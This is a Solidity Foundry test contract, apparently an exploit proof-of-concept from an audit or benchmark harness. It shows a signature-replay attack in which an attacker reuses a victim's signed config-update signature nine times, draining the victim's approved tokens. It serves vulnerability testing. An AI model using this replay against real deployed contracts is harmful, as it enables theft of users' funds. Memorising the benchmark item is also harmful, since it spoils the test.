// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_456_L00_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentAndProof(address victim, address worker, bytes32 projectId)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "initialConfig",
            worker,
            "app.crestal.network",
            address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proofBase64");
    }

    function _signUpdate(uint256 pk, bytes32 projectId, string memory updatedConfig)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest =
            blueprint.getRequestDeploymentDigest(projectId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = address(0xBAD);
        address worker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        _fundVictim(victim);

        bytes32 projectId = keccak256("replay-project");
        bytes32 requestID = _createAgentAndProof(victim, worker, projectId);

        string memory updatedConfig = "updatedConfig";
        bytes memory signature = _signUpdate(victimPk, projectId, updatedConfig);

        // Legitimate victim update: pays 100e18 once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            signature
        );

        // Attacker replays the same signature 9 times, draining the remaining 900e18.
        for (uint256 i = 0; i < 9; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken),
                projectId,
                requestID,
                updatedConfig,
                signature
            );
        }

        assertEq(mockToken.balanceOf(victim), 0, "victim should be drained");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            1000e18,
            "fees should be collected ten times"
        );
    }
}
